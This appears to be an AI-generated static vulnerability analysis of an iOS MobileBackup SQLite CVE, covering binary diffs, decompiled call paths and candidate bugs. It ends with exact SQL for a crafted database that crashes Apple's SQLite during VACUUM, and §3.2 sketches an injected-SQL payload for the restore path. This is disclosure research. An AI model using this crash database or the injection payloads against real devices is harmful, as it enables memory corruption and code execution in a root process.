# 92 — CVE-2026-145459 (MobileBackup): the SQLite bug behind the 5-path denylist

> **NOTICE — AI-GENERATED SECURITY RESEARCH.** Written by an autonomous agent; expect slop, re-verify.
> Authorized research on the owner's device and Apple's publicly-shipped firmware; coordinated-disclosure
> aim. Every claim cites an address, a string, an instruction, a hash or a named symbol; nothing here is a weapon.
> Static only, read-only Mac, no device, no kext loading, no sudo, no DART/MSR. No existing doc was modified.
> Builds on `91_mobilebackup_145459.md` (the 27.3 → 27.3.1 diff and predicate); this doc goes after the
> **underlying bug that 27.3.1 did not fix**.

Inputs (staged in `<workdir>/mb145459/` and
`<samples>/mb145459/`):

| binary | source | size | sha256 |
|---|---|---|---|
| `libsqlite3_24C101.dylib` | iPhone17,5 27.3.1 (24C101) `/usr/lib/libsqlite3.dylib` | 1,937,408 | `7d0cfeb453121e7a3af01fb1d3505e73bfacc890c7287f941ced20a0be1e777b` |
| `273sql69/libsqlite3.dylib` | iPhone17,5 27.3 (24C69), same path | 1,937,408 | `7d0cfeb453121e7a3af01fb1d3505e73bfacc890c7287f941ced20a0be1e777b` (**identical to 27.3.1**) |
| `sqlite270/libsqlite3.dylib` | 24A435 (27.0) DSC | 1,951,304 | `b8f59324d7342045c4ef7fdd82bf6f8c5695311be0e62f68120efd921d88be32` |
| `libsqlite3_24C65.dylib` | 24C65 (27.3 line) DSC, decompiled here | 1,951,360 | `17306ad04624440823cc652b1e64bf57c5affa10fadc9a105f84e0d82db473e5` |
| `MobileBackup_24C69` / `MobileBackup_24C101` | `MobileBackup.framework/MobileBackup` | 528,384 | `b02d6db4…` / `38e6c83e…` |
| `backupd_24C69` / `backupd_24C101` | `MobileBackup.framework/backupd` | 4,300,608 / 4,257,888 | `2d09bf6f…` / `52333716…` |
| `o1prep.db` | crash-oracle DB (see §4) | 20,480 | `770c5c3ac28d2a9e166af8d69c49621da1b75dfaea9ff88e001c8b58253b66ab` |

Grades (project convention): **PROVEN** both-side instruction/data receipts for the exact claim;
**CONFIRMED** one-side receipt + a named string/symbol/config agreeing; **SHAPE** the shape fits but a
link cannot be proven from the artifacts; **REFUTED** the premise fails.

---

## 0. Verdict up front

| # | Question | Answer | Grade |
|---|---|---|---|
| 1 | Did SQLite change between 27.3 and 27.3.1? | **No.** iPhone17,5 27.3 (24C69) and 27.3.1 (24C101) `libsqlite3.dylib` are **byte-identical** (`7d0cfeb4…`, same size, same source id). The 27.3.1 ipsw-diffs updated-DSC list has no `libsqlite3.dylib`. `MobileBackup.framework/MobileBackup` was rebuilt (UUID changed) but differs **only in the version string** (`3039.60.5` → `3039.62.1`; 207 exports identical). | **PROVEN** |
| 2 | What SQLite is iOS 27.3.1 actually running? | `3.54.0`, source id `2026-04-09 12:25:13 8fa8248e303219400c646a885e36dfc52eae33d83f4412e3f369b2be5373aapl`. That date is 44 min after upstream **3.53.0** (2026-04-09 11:41:38, `4525003a…`); upstream 3.54.0 was released 2026-10-09, 3.54.1 on 2026-10-16 and 3.55.0 on 2026-12-07. The Apple binary therefore predates **all** post-April SQLite security fixes (see §3.1). | **PROVEN** (version/source id, missing fixes) / **CONFIRMED** (base = 3.53.0-era fork) |
| 3 | What does "SQLite processing during backup" do? | `MBSQLiteFileHandle` opens the attacker file `sqlite3_open_v2(...,READONLY,0)`, runs `PRAGMA page_count`/`freelist_count`, and either runs **`_sqlite3_db_copy_compact(dst,src,0)` → `VACUUM "main" INTO '<tmp>'`** or copies it with **`sqlite3_file_control(dst,0,SQLITE_REPLACE_DATABASE=0x66,src)`** + `sqlite3_wal_checkpoint_v2`. The iCloud path also runs `_sqlite3_apple_archive` (op 2 = copy + **plain `VACUUM`**; op 1 = SQL dump). | **PROVEN** (backupd + libsqlite3 decompile) |
| 4 | Is the underlying bug fixed in 27.3.1? | **No.** libsqlite3 is byte-identical 27.3 → 27.3.1 and still contains the pre-fix code. 27.3.1 only adds the 5-path denylist in `backupd`/`BackupAgent2`. App-container DBs and all other domains are still processed and still hit the vulnerable VACUUM code. | **PROVEN** (binary identity + decompile) |
| 5 | **Single most promising bug candidate** | **SQLite VACUUM corrupt-schema SQL injection → R-Tree UAF**: a malicious DB carries a `sqlite_schema` row `type='index'` whose `sql` is a `CREATE TRIGGER ...` (plus a virtual table row with `rootpage != 0` and no shadow-table rows). `sqlite3RunVacuum()`'s `execSql` only checks that returned schema text begins with `"CRE"` or `"INS"`, so it **executes the attacker's CREATE TRIGGER in the vacuum DB**; the trigger fires during VACUUM's table copy, leaves an R-Tree blob handle open on the vacuum DB, and closing it UAFs. Apple's 3.54.0 has the old 3-byte check and lacks the `sqlite3VtabRollback()` fix. | **PROVEN** code presence/reachability; **CONFIRMED** crash on identical-source-id macOS libsqlite3; **SHAPE** that this exact chain is the in-the-wild exploit |
| 6 | Is there an easy crash oracle? | **Yes.** A 20 KB crafted SQLite DB (SQL in §4) makes Apple's 3.54.0 `VACUUM` and `VACUUM "main" INTO` **SIGSEGV (exit 139)** on the Mac (`/usr/bin/sqlite3` and a C harness linked to `/usr/lib/libsqlite3.dylib`, both source id `8fa8248e…aapl`). On device it should SIGSEGV `backupd` when the backup engine runs VACUUM on the DB. | **PROVEN** (local, same source id) / **CONFIRMED** (backupd call path) |
| 7 | Does CISA's CWE support SQL-injection root cause? | NVD/CISA-ADP assigned **CWE-89 (SQL Injection)** to CVE-2026-145459 (Apple's CNA record has no CWE). The VACUUM schema-SQL execution is literally SQL injection into SQLite's own VACUUM schema replay; the same DB also enables SQL injection in MobileBackup's archive/unarchive path via surplus SQL text. | **CONFIRMED** (advisory metadata) / **SHAPE** (causal link) |

**One sentence:** 27.3.1 does not fix SQLite — it stops `backupd` from opening SQLite DBs in five Messages folders,
but the same unchanged Apple SQLite 3.54.0 (April 2026 fork, missing all post-April SQLite fixes) still runs
`VACUUM`/`VACUUM INTO` on any backed-up DB, where a corrupt `sqlite_schema` row with `type='index'` and
`sql='CREATE TRIGGER …'` is executed by `execSql` (old `"CRE"`/`"INS"` check) and can drive an R-Tree UAF.

---

## 1. Binary / version receipts

### 1.1 libsqlite3 is unchanged 27.3 → 27.3.1

```
27.3   (24C69)  libsqlite3.dylib  size 1,937,408  sha256 7d0cfeb453121e7a3af01fb1d3505e73bfacc890c7287f941ced20a0be1e777b
27.3.1 (24C101) libsqlite3.dylib  size 1,937,408  sha256 7d0cfeb453121e7a3af01fb1d3505e73bfacc890c7287f941ced20a0be1e777b
```

- `strings` in both: `3.54.0` and `2026-04-09 12:25:13 8fa8248e303219400c646a885e36dfc52eae33d83f4412e3f369b2be5373aapl`
  (same `aapl` suffix in both). `otool -L`: `/usr/lib/libsqlite3.dylib` current version `408.0.0`.
- `nm -gU` key symbols have the same addresses in both (`__sqlite3_apple_archive` `0x19e800b18`,
  `__sqlite3_apple_unarchive` `0x19e8025d8`, `__sqlite3_db_copy_compact` `0x19e820edc`,
  `sqlite3_file_control` `0x19e81df90`).
- The 27.3.1 ipsw-diffs README (iPhone18,1 24C69 → 24C101) lists only 6 updated DSC dylibs
  (WebKit, Anvil, SafariShared, WebCore, libboringssl, libswiftPrespecialized) — **no libsqlite3**.
- 27.0 (24A435) `sqlite270/libsqlite3.dylib` also reports the same `3.54.0` source id
  `8fa8248e…aapl`; only the file hash/size differs (`b8f59324…`, 1,951,304 bytes).

### 1.2 MobileBackup framework dylib 24C69 → 24C101

- `273mb69/MobileBackup` (24C69, 528,384 B) vs `2731_mb/MobileBackup` (24C101, 528,384 B):
  - LC_UUID `78ED9AAF-43C5-3C19-9463-59C043AAF4FC` → `248519DF-752B-3173-832F-2042953BC046`;
  - 207 exported symbols identical (`nm -gU` set diff empty);
  - `strings` set diff is **only** `@(#)PROGRAM:MobileBackup PROJECT:MobileBackup-3039.60.5` →
    `3039.62.1`. No functional change (matches the 24C69 → 24C101 backupd-only functional diff in doc 91).

### 1.3 What upstream SQLite fixed after Apple's April 9 fork

Downloaded amalgamations from `sqlite.org` (`3.53.0`, `3.54.0`, `3.55.0`) and the SQLite GitHub mirror
(current `master` + per-commit patches) in `T/opencode/sqsrc/`. Selected fixes absent from Apple's
3.54.0 (`8fa8248e…`, 2026-04-09):

| Date (upstream) | Fix | Reachable from backupd's DB processing? |
|---|---|---|
| 2026-05-25 / 06-10 | `pager.c`: 1-byte overwrite and buffer overrun in **super-journal name** handling (`readSuperJournal`, `pager_delsuper`) | If a crafted `-journal` sibling is present and a hot-journal rollback is attempted |
| 2026-06-12 / 08-16 | `wal.c`: corrupt WAL page size (`szPage==0`) in read-only WAL/SHM; WAL frame page not fully initialized when WAL/db page sizes disagree | If a crafted `-wal`/`-shm` pair is present; backupd opens the DB READONLY and also treats `-wal` files as SQLite journals |
| 2026-10-02 | `prepare.c`: **reject surplus SQL text after the CREATE statement in `sqlite_schema.sql`** (`zEnd[0]`) | **Yes** — Apple's `sqlite3InitCallback` still passes `pzTail=0` and accepts it; enables SQL injection in dump/unarchive and schema replay |
| 2026-11-30 / 12-01 | `build.c`: defensive mode blocks `CREATE INDEX` on shadow tables; DROP VIEW run-time reset | VACUUM/DDL paths |
| 2026-12-04 | `vacuum.c`: only rows from a SELECT are run, so corrupt `INSERT…RETURNING` cannot recurse `execSql` unboundedly | **Yes** — VACUUM |
| 2026-12-08 | `build.c`: avoid OOB read / UAF when a corrupt schema has an explicit index colliding with an `sqlite_autoindex_*` implicit index name | **Yes** — schema load |
| 2026-12-18/19 | `vacuum.c`: **`execSql` prefix check tightened** to `"CREATE TABLE "`, `"CREATE INDEX "`, `"CREATE UNIQUE INDEX "`, `"INSERT INTO "` (old check only `"CRE"`/`"INS"`); **`sqlite3VtabRollback(db)`** before closing vacuum DB (R-Tree/vtab transaction UAF, "bug 28") | **Yes** — exactly the `VACUUM`/`VACUUM INTO` paths backupd runs |
| 2026-12-19/20 | `btree.c` corrupt-page hardening (`sqlite3BtreeTransferRow` overflow-page check, `sqlite3BtreeDelete` cell bounds, `balance()` parent check, auto-vacuum COMMIT UAF, etc.); `wal.c` 0xFFFFFFFE page-number enforcement; `build.c` index-on-`sqlite_schema` malformed; `fts3.c`/`fts5.c` corrupt-record buffer overflows | Partly — VACUUM reads/copies attacker b-trees; FTS3/4/5 need vtab instantiation/query/merge |

### 1.4 Direct binary proof that Apple's libsqlite3 is pre-fix

Decompiled from `libsqlite3_24C65.dylib` (same source id `8fa8248e…`, same key symbol addresses as
27.3/27.3.1):

1. **Surplus SQL text accepted on schema load** — `sqlite3InitCallback` at `0x19e7a3164` calls
   `sub_19e7986d8(v1, x2->field_20, 0xffffffff, 0, 0, &local_48, 0)`; the last argument is `pzTail = 0`.
   The upstream fix passes `&zEnd` and rejects `zEnd[0] != 0`. There is no trailing-text check in the
   Apple callback (`corruptSchema` at `0x19e852d34` only handles prepare errors/orphan/rootpage).
   Local check on `/usr/bin/sqlite3` (same 3.54.0 source id): a DB whose `sqlite_schema.sql` is
   `CREATE TABLE t1(a,b,c); SELECT 'hi!'` reopens without error (fixed 3.55.0 would report
   `malformed database schema`).
2. **VACUUM `execSql` still has the 3-byte `CRE`/`INS` check** — `sqlite3RunVacuum` at `0x19e84b738`
   calls `sub_19e854714` (`execSql`). In `sub_19e854714`, after `sqlite3_column_text(stmt,0)`:
   - `v15 == 0x49` (`'I'`): accepts if bytes are `'I','N','S'`;
   - else `v15 == 0x43` (`'C'`): accepts if bytes are `'C','R','E'`;
   - otherwise `continue` (skip); accepted text is executed recursively via `sub_19e854890`.
   The Dec 19 upstream fix requires `"CREATE TABLE "`, `"CREATE INDEX "`, `"CREATE UNIQUE INDEX "` or
   `"INSERT INTO "`. Apple's binary has **none** of those longer prefix checks.
3. **No `sqlite3VtabRollback(db)` before closing the vacuum DB** — at end-of-vacuum label
   `L_19e84bd74` (`0x19e84b738` pseudocode), after restoring flags the code calls
   `sub_19e7fb524(v1, -1, 0, 1)` (`sqlite3BtreeSetPageSize(pMain,-1,0,1)`), then if `pDb != 0`
   `sub_19e7e744c(pDb->pBt)` (`sqlite3BtreeClose`), then `sub_19e80d90c` (`sqlite3ResetAllSchemasOfConnection`).
   There is no vtab rollback call in between. The upstream Dec 18/19 fix inserts
   `sqlite3VtabRollback(db)` right before `sqlite3BtreeClose(pDb->pBt)`.
4. `_sqlite3_apple_archive` calls `sqlite3_db_config(db, 0x3ee, 1, 0)` (`0x3ee = 1006 =
   SQLITE_DBCONFIG_NO_CKPT_ON_CLOSE` in 3.53/3.54 headers) on the archive connections — it is **not**
   enabling extension loading (`1005 = ENABLE_LOAD_EXTENSION`). No evidence of `load_extension` being
   enabled by backupd's own connections.

---

## 2. The SQLite-processing path in backupd (24C69 addresses)

### 2.1 `MBSQLiteFileHandle` and callers

| Function | Addr (`backupd_24C69`) | What it does |
|---|---|---|
| `+[MBSQLiteFileHandle isSQLiteFileAtPath:result:error:]` | `0x100167068` | path-length guard `len > 0x400-(len("/private")+len("-journal"))`; lstat-flag check; opens handle; calls `isSQLiteFileHandle:result:error:` |
| `+[MBSQLiteFileHandle isSQLiteFileHandle:result:error:]` | `0x1001671d4` | `fgetattrlist` regular-file check; `pread(fd, buf, 0x10, 0)`; magic compare `0x66206574694c5153` ("SQLite f") and `0x332074616d726f` ("ormat 3") — no extension check |
| `+[MBSQLiteFileHandle calculateFreeListRatioForDatabase:outRatio:error:]` | `0x1001675a0` | `sqlite3_open_v2(path, &db, 1 /*READONLY*/, 0)`; `PRAGMA page_count`; `PRAGMA freelist_count`; ratio = freelist/pages; `sqlite3_close` |
| `+[MBSQLiteFileHandle executePragma:withDatabase:]` | `0x10016945c` | `sqlite3_prepare` on `[NSString stringWithFormat:pragma]`; used with fixed pragma strings |
| `+[MBSQLiteFileHandle compactSQLiteDatabaseAtPath:toPath:error:]` | `0x1001679d0` | opens source READONLY; `_sqlite3_db_copy_compact(destPath, db, 0)`; lchown/lchmod/setAttributes; log "Compacting SQLite database at %@ to %@" |
| `+[MBSQLiteFileHandle copySQLiteFileAtPath:toPath:timeout:error:]` | `0x100168448` | opens source READONLY (`1`), opens dest `sqliteOpenFlagForProtectionClass|6`; `sqlite3_file_control(dest, 0, 0x66, src)` (`SQLITE_REPLACE_DATABASE`); `sqlite3_wal_checkpoint_v2(dest, 0, 2, 0, 0)`; close; log "Checkpointed copied SQLite file…" |
| `-[MBCKFile _compactSQLiteDatabaseAtPath:temporaryDirectory:account:error:]` | `0x1000911a0` | computes freelist ratio; if `ratio <= 0.3` (or `shouldForceVacuum == 0` comparison) calls `copySQLiteFileAtPath` (REPLACE_DATABASE), else calls `compactSQLiteDatabaseAtPath` (VACUUM INTO) |
| `-[MBCKFile _scrubSQLiteDatabaseWithEngine:temporaryDirectory:error:]` | `0x100091588` | first `_copySQLiteDatabaseAtPath` (REPLACE_DATABASE copy), then plugin scrub hooks; if none, calls `compactSQLiteDatabaseAtPath:toPath:error:` (VACUUM INTO) directly on the copy |
| `-[MBDriveBackupEngine _compactSQLiteDatabaseAtPath:file:error:]` | `0x1001cddf0` | non-device-transfer engine: `compactSQLiteDatabaseAtPath` (VACUUM INTO) first, fallback `copySQLiteFileAtPath`; device-transfer engine: `copySQLiteFileAtPath` only |
| `-[MBFileEncodingTask _archive]` | `0x1001fd524` | encodingMethod 3 (`CompressedSQLiteBinary`) → `_sqlite3_apple_archive(..., opType=2, ...)`; encodingMethod 2 (`CompressedSQLiteText`) → opType=1; call at `0x1001fd700` |
| `-[MBFileEncodingTask _unarchive]` | `0x1001fe218` | calls `_sqlite3_apple_unarchive` at `0x1001fe398` (restore/decode path) |

The 27.3.1 predicate (doc 91) gates `MBCKFile isSQLiteFile`, `MBFileScanner _foundFile:`,
`_uploadModifiedAssetsForDomain_block_invoke` and `MBDriveBackupEngine fileHandleWithPath:` for the five
Messages folders. Everywhere else (e.g. `AppDomain-*`) all the functions above still run on 27.3.1.

### 2.2 `_sqlite3_apple_archive` / `_sqlite3_apple_unarchive` (libsqlite3)

`__sqlite3_apple_archive` at `0x19e800b18` (op type in `x3`; compression algorithm in `x4`):

- calls `_sqlite3_apple_archive_type(x0, &type, err)` at `0x19e800730`; requires `type == 3`
  (`"SQLite format 3\0"` magic). Type 4/5 are `"SQLite ARCHIVE_APPLE_1"` archives.
- **op 2 (binary archive, `x3 == 2`)**:
  - opens source READONLY; `sqlite3_db_config(db, 0x3ee /*NO_CKPT_ON_CLOSE*/, 1, 0)`;
  - creates temp name from `confstr(0x10001)` + `/tmpsqlitearchiveXXXXXX` (`sub_19e80335c`);
  - opens temp DB RW; `sqlite3_file_control(temp, 0, 0x66, src)` (`SQLITE_REPLACE_DATABASE`);
  - runs `select name,sql from sqlite_master where type = 'index' and rootpage != 0` (callback
    `sub_19e803814` stores `name`/`sql` arrays; 0x100 initial capacity, +0x200 growth);
  - for each index: `sqlite3_mprintf("DROP INDEX IF EXISTS \"%w\"", name)` + `sqlite3_exec`;
  - `BEGIN EXCLUSIVE`, `COMMIT`, **`VACUUM`** (plain), `pragma journal_mode = wal` (if needed);
  - concatenates the collected index `sql` strings with `";\n"` (`sqlite3_mprintf`), compresses them
    with `compression_stream` (LZFSE etc.) into the archive header, compresses the temp DB to dst;
  - writes header `SQLite ARCHIVE_APPLE_1,...` via `sub_19e803594`.
- **op 1 (SQL text archive, `x3 == 1`)**:
  - opens source READONLY, copies to temp via `SQLITE_REPLACE_DATABASE`, reads pragmas
    (`legacy_file_format`, `encoding`, `page_size`, `auto_vacuum`, `application_id`, `user_version`,
    `journal_mode`) and builds a SQL preamble;
  - starts a "sql dump" thread (`sub_19e8034e0` → `sub_19e8040cc`, shell-style `.dump` using
    `sub_19e8044b0` callback and `sub_19e8042c0` schema query) writing SQL text into a pipe; main thread
    compresses the pipe to dst;
  - queries: `SELECT name,type,sql FROM sqlite_schema…`, `PRAGMA table_info=%Q`,
    `SELECT 1 FROM pragma_index_list(%Q) WHERE origin='pk'`, `SELECT … FROM "table"`; identifiers are
    quoted by shell-style logic (`%Q`/`%w`).
- **op 3 (`x3 == 3`)**: copy DB + `-wal` + `-journal` sidecars (`sub_19e802500`) — used by
  `_sqlite3_apple_unarchive`? (unarchive calls `sub_19e802500` for type 3/5 copy path).

`__sqlite3_apple_unarchive` at `0x19e8025d8`:
- type 4 (SQL text archive): decompresses SQL text and executes statements with `sqlite3_exec` on the
  destination DB (the SQL text came from the DB's `sqlite_schema.sql` and data via the dump).
- type 5 (binary archive): decompresses the main DB to dst; if the archive header carries the compressed
  index-SQL blob (`v88 != 0`), opens dst RW and splits the blob on `";\n"`, executing each chunk with
  `sqlite3_exec` (`sqlite3_open_v2(dst, ..., flags|2, 0)`).
- Note (restore-only): archive header reader `sub_19e800968` reads bytes after the 22-byte magic into a
  0x400 heap buffer until `\n` or `v2 >= 0x3ff`, and does not explicitly NUL-terminate if the line fills
  the buffer before `strchr`/parsing (`sub_1a00ddfe0`). That is a potential OOB read on a crafted archive
  file during **unarchive**, not during backup; grade **SHAPE** for this CVE.

### 2.3 What SQLite parses in the READONLY open

- `sqlite3_open_v2(READONLY)` itself does not read schema pages; it initialises the pager/VFS.
- In our local test against the crafted DB (§4), `sqlite3_open_v2(...,SQLITE_OPEN_READONLY)` returned 0,
  then `PRAGMA page_count` returned `SQLITE_CORRUPT` (`malformed database schema (tr)`) — i.e. **schema
  loading is triggered by the PRAGMA path**, and `VACUUM`/`VACUUM INTO` sets `SQLITE_WriteSchema`
  internally and continues into the vulnerable schema replay.
- `VACUUM` (`sqlite3RunVacuum` at `0x19e84b738`) executes, through `execSql` (`sub_19e854714`):
  1. `ATTACH '<out>' AS vacuum_<rand>`;
  2. `SELECT sql FROM "main".sqlite_schema WHERE type='table' AND name<>'sqlite_sequence' AND coalesce(rootpage,1)>0`;
  3. `SELECT sql FROM "main".sqlite_schema WHERE type='index'`;
  4. `SELECT 'INSERT INTO vacuum_db.'||quote(name)||' SELECT*FROM"main".'||quote(name) FROM vacuum_db.sqlite_schema WHERE type='table' AND coalesce(rootpage,1)>0`;
  5. `INSERT INTO vacuum_db.sqlite_schema SELECT*FROM "main".sqlite_schema WHERE type IN('view','trigger') OR (type='table' AND rootpage=0)`.
  The SELECTs return attacker-controlled `sql` text; `execSql` recursively prepares/executes any returned
  text whose first 3 bytes are `CRE` or `INS` (old check). That is the injection point.

---

## 3. Bug candidates

### 3.1 Most promising: VACUUM corrupt-schema SQL injection → R-Tree UAF (bug 28)

**Mechanism (PROVEN from upstream test + Apple binary):**

1. Attacker writes a SQLite DB with:
   - a normal table `t(a)` with at least one row and a legitimate unique index `ti` (so VACUUM's
     `SELECT sql FROM sqlite_schema WHERE type='index'` has a real CREATE INDEX row to copy);
   - a virtual table row `r` (`CREATE VIRTUAL TABLE r USING rtree(id,x0,x1)`) whose `rootpage` is set
     non-zero (e.g. 2) and whose `r_*` shadow-table rows are removed from `sqlite_schema`;
   - an extra `sqlite_schema` row with `type='index'`, `name='tr'`, `tbl_name='t'`, `rootpage=0`,
     `sql='CREATE TRIGGER tr AFTER INSERT ON t BEGIN INSERT INTO r VALUES(1,0,1); END'`.
2. `sqlite3InitCallback` accepts this schema because it only checks that `sql` starts with `CR`/`cr`
   (CREATE) and does not verify that the parsed statement type matches the `type` column; a
   `CREATE TRIGGER` row with `type='index'` passes.
3. backupd runs `VACUUM` (archive op 2 on the temp copy) or `VACUUM "main" INTO '<tmp>'`
   (`_sqlite3_db_copy_compact`, via `MBSQLiteFileHandle compactSQLiteDatabaseAtPath` /
   `MBDriveBackupEngine _compactSQLiteDatabaseAtPath` / `MBCKFile _scrubSQLiteDatabaseWithEngine`).
4. Inside `sqlite3RunVacuum`, the second `execSql` SELECT returns the `type='index'` row's `sql` text
   (`CREATE TRIGGER …`). Because it starts with `"CRE"`, Apple's `execSql` executes it on the vacuum DB.
   The trigger now exists in `vacuum_db`.
5. The copy step `INSERT INTO vacuum_db."t" SELECT * FROM main."t"` fires the trigger, which inserts
   into the R-Tree virtual table `r` whose shadow tables (`r_rowid`, `r_node`, `r_parent`) are missing
   from the main schema. Per the upstream fix message, this leaves the R-Tree with an open blob handle
   on the vacuum DB; when VACUUM closes/detaches the vacuum DB, the open handle is used after free
   (UAF) — or an error/rollback path touches freed state. The Dec 18/19 upstream fixes add
   `sqlite3VtabRollback(db)` before closing the vacuum DB and restrict `execSql` to only
   `CREATE TABLE`/`CREATE INDEX`/`CREATE UNIQUE INDEX`/`INSERT INTO` text.
6. On Apple 3.54.0, both fixes are absent (proven §1.4). Local test: `VACUUM` and
   `VACUUM "main" INTO` both **SIGSEGV (exit 139)** on `/usr/bin/sqlite3` 3.54.0 `8fa8248e…aapl`
   and on a C harness linked to `/usr/lib/libsqlite3.dylib` (§4).
7. Impact: `backupd` runs as root with broad entitlements (doc 91: `files.absolute-path.read-write=/var/`,
   `rootless.install`, `InstallCoordination.allowed`, etc.). A UAF/controlled heap corruption in
   `libsqlite3` inside `backupd` is an arbitrary-code-execution primitive in that process. The exact
   in-the-wild heap-grooming/control-flow step is **SHAPE** from static analysis alone, but the crash
   and the vulnerable code path are proven.

**Why this fits CVE-2026-145459:**
- Advisory: "Processing a maliciously crafted SQLite database may lead to arbitrary code execution" /
  "restricting folders where SQLite databases are processed during backup." The trigger is exactly
  backupd's SQLite processing (`VACUUM`/`VACUUM INTO`) of a malicious DB.
- 27.3.1 only adds the 5-path denylist in `backupd`/`BackupAgent2`; `libsqlite3` is byte-identical
  27.3 → 27.3.1 and still has the old `execSql` prefix check and no `sqlite3VtabRollback`. So the
  underlying bug is explicitly **not** fixed.
- The CISA-ADP CWE for the CVE is **CWE-89 (SQL Injection)**; the root cause is attacker SQL from
  `sqlite_schema.sql` being executed by VACUUM's `execSql` schema replay.
- The upstream fix landed 2026-12-18/19 (SQLite trunk, "anthropic-20261216 bug 28" / "OSS Scanner
  report bug 28"), two days before iOS 27.3.1 (2026-12-21). Apple did not ship a libsqlite3 update.

**Reachability on 27.3.1:** the five Messages folders are skipped by the predicate (so the remote
message-attachment vector is closed by default), but any app container (`AppDomain-*`) or other domain
still goes through `MBDriveBackupEngine fileHandleWithPath:` / `MBCKFile isSQLiteFile` → VACUUM. So on
27.3.1 the same crash oracle should still fire from a file in an app's own container when a local
backup/Finder backup/iCloud backup processes it — **CONFIRMED** code path, **SHAPE** for a remote
attacker on 27.3.1 (an app must write the DB into its container; a third-party app cannot write the
Messages folders).

### 3.2 Secondary candidate: surplus SQL text in `sqlite_schema.sql` + unarchive SQL execution

- Apple's `sqlite3InitCallback` passes `pzTail=0` (proven §1.4), so a schema row whose `sql` is
  `CREATE TABLE t(...); <arbitrary SQL>` loads without error on 3.54.0 (locally confirmed: the DB
  reopens and `SELECT * FROM t1` works). Fixed upstream 2026-10-02 (in 3.54.0 upstream, not in Apple's
  April fork).
- During backup, `_sqlite3_apple_archive` op 2 collects the raw `sql` text of `type='index'` rows and
  stores it compressed in the archive header; op 1 dumps raw schema text into the SQL text archive.
  During **unarchive** (restore), `_sqlite3_apple_unarchive` executes the decompressed index-SQL blob
  split on `";\n"` via `sqlite3_exec` (type 5), and executes the decompressed SQL dump via `sqlite3_exec`
  (type 4). A malicious index/table `sql` field containing `;\nATTACH DATABASE '/path' AS x; CREATE
  TABLE x.pwn(...)` would therefore execute arbitrary SQL in the restoring root process (backupd /
  BackupAgent2), e.g. write files as root or abuse SQL functions. This is a real **SQL injection**
  (CWE-89) in the MobileBackup archive design, but it triggers on restore, not during the backup scan;
  the 27.3.1 fix blocks the DB from being archived as SQLite in the first place for the 5 folders.
  Grade: **CONFIRMED** code path/SQL execution; **SHAPE** as the exploited vector (needs a restore).
- This candidate may actually be the CWE-89 root cause if the in-the-wild exploit used an archive
  round-trip rather than a backup-time UAF; keep it as candidate #2.

### 3.3 Other absent SQLite fixes worth testing

| Candidate | Fix date | Why plausible | Grade |
|---|---|---|---|
| `sqlite3_autoindex_*` name collision UAF/OOB on schema load (commit `e6289517ea`, 2026-12-08) | 2026-12-08 | Single-file DB; triggers on schema load (any PRAGMA/VACUUM); upstream says "use-after-free (or assertion fault `p==pIndex`)". Local 3.54.0 CLI run of the upstream test returned `out of memory (7)` rather than crashing (release build), so not a deterministic crash oracle here. | **CONFIRMED** bug in Apple build (pre-fix), **SHAPE** as exploited bug |
| `INSERT…RETURNING` recursion in VACUUM `execSql` (commit `eca6785f35`, 2026-12-04) | 2026-12-04 | In 3.54.0 `execSql` asserts `zSql` starts with SELECT but release builds execute rows from any `INSERT…RETURNING` whose text starts with `CRE`/`INS`, allowing unbounded recursion / SQL replay during VACUUM. | **CONFIRMED** code presence, **SHAPE** exploit |
| WAL corrupt page size / uninitialised WAL frame (commits `124f449319` 2026-06-12, `e5bf119821` 2026-08-16, `ac1dd97f22` 2026-10-23) | Jun–Oct 2026 | `MBSQLiteFileHandle`/scanner explicitly handle `-wal`/`-shm`; `unixReplaceDatabase` copies WAL/SHM and opens the DB. Needs a DB + matching `-wal`/`-shm` siblings in the same folder (attacker must land two files with matching base names). | **CONFIRMED** missing fixes, **SHAPE** delivery |
| Super-journal 1-byte overwrite / buffer overrun (commits `e1233bb609` 2026-05-25, `dacabb4a33` 2026-06-10) | May–Jun 2026 | `-journal` files are explicitly treated as SQLite journals by `MBFileScanner`; hot-journal rollback in READONLY/REPLACE_DATABASE paths; needs `-journal` sibling. | **CONFIRMED** missing fixes, **SHAPE** delivery |
| FTS3/4/5 corrupt-record overflows (Dec 18–19, 2026) | Dec 2026 | VACUUM/schema load can instantiate virtual tables; FTS3/4 segment merge bugs need DML/merge, FTS5 query bugs need queries — less directly reachable from backupd's fixed queries/VACUUM. | **SHAPE** |
| `_sqlite3_apple_unarchive` header-line non-NUL-termination (0x400 buffer) | Apple-only | OOB read in restore/unarchive only; not backup scan. | **SHAPE** |

### 3.4 Apple-custom code review

- `_sqlite3_apple_archive` op 2 callback `sub_19e803814` grows two arrays (`cap` starts 0x100, grows by
  0x200) and strdup-like copies (`sub_1a00d09d0` with `strlen+1`); NULL name/sql handled; no obvious
  overflow.
- `_sqlite3_apple_archive` path-array construction at `L_19e8023d4` allocates generously
  (`len(main)+9 + len(wal)+0x12 + len(journal)+9 + 8`) before copying; no overflow seen.
- `_sqlite3_apple_archive` op 2 `DROP INDEX IF EXISTS "%w"` uses `%w` (doubles `"`); not injectable.
- `_sqlite3_db_copy_compact` (`0x19e820edc`) executes `VACUUM "%w" INTO '%q'` with database name from
  `x2` (backupd passes `0`) and destination path from backupd temp dir; not attacker-injected.
- `sqlite3_file_control` (`0x19e81df90`) delegates op `0x66` to the VFS xFileControl; the replacement
  logic is in the unix VFS (`sub_19e7f6b4c`, `unixReplaceDatabase`), which copies main/`-wal`/`-shm`
  to `tmpsqlitereplacedbXXXXXX` and runs `BEGIN DEFERRED; PRAGMA schema_version` on source/dest.
  No obvious memory bug found there in the reviewed paths; its schema-version PRAGMA is another place
  schema loading can be triggered.
- Conclusion: the Apple-custom wrappers are mostly plumbing around SQLite; the vulnerability is in the
  SQLite core that they invoke (or in the unarchive SQL execution design).

---

## 4. Crash oracle

### 4.1 Crafted DB (single 20 KB file; no sidecars)

Exact SQL (run with `/usr/bin/sqlite3` 3.54.0; the file is then self-contained):

```sql
PRAGMA writable_schema=ON;
CREATE TABLE t(a);
INSERT INTO t VALUES(1);
CREATE VIRTUAL TABLE r USING rtree(id, x0, x1);
UPDATE sqlite_schema SET rootpage=2 WHERE name='r';
DELETE FROM sqlite_schema WHERE name GLOB 'r_*';
INSERT INTO sqlite_schema VALUES('index', 'tr', 't', 0,
  'CREATE TRIGGER tr AFTER INSERT ON t BEGIN INSERT INTO r VALUES(1,0,1); END'
);
PRAGMA writable_schema=RESET;
-- save this file; do NOT run VACUUM on the build host if you want to keep the DB
```

